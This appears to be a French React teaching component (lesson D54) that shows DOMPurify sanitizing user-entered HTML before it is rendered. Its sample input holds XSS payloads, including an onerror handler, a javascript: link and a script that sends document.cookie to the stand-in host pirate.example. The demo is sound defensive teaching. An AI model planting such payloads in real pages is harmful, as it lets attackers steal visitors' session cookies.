import DOMPurify from 'dompurify'
import { useState } from 'react'

export const titre = 'D54 · DOMPurify : avant / après'
export const objectif = 'Savoir que tout HTML saisi par des humains passe par DOMPurify.sanitize avant d’entrer dans le DOM par dangerouslySetInnerHTML.'

export const PIEGE = '<p>Option <strong>SLAM</strong></p>\n<img src="x" onerror="alert(\'xss\')">\n<a href="javascript:alert(1)">brochure</a>\n<script>fetch("https://pirate.example/?c=" + document.cookie)</script>'

export default function DemoDomPurify() {
  const [html, setHtml] = useState(PIEGE)
  const sain = DOMPurify.sanitize(html)
  // DOMPurify.removed : ce que le dernier sanitize a retiré
  const retires = DOMPurify.removed.map((r) => ('attribute' in r ? `attribut ${r.attribute?.name}` : `balise <${r.element.nodeName.toLowerCase()}>`))

  return (
    <div className="carte">
      <label>
        HTML saisi
        <textarea rows={5} cols={80} value={html} onChange={(e) => setHtml(e.target.value)} />
      </label>
      <p>Après DOMPurify (texte) :</p>
      <pre>{sain}</pre>
      <p>Retiré : {retires.join(', ') || 'rien'}</p>
      <p>Rendu :</p>
      <div className="carte" dangerouslySetInnerHTML={{ __html: sain }} />
    </div>
  )
}
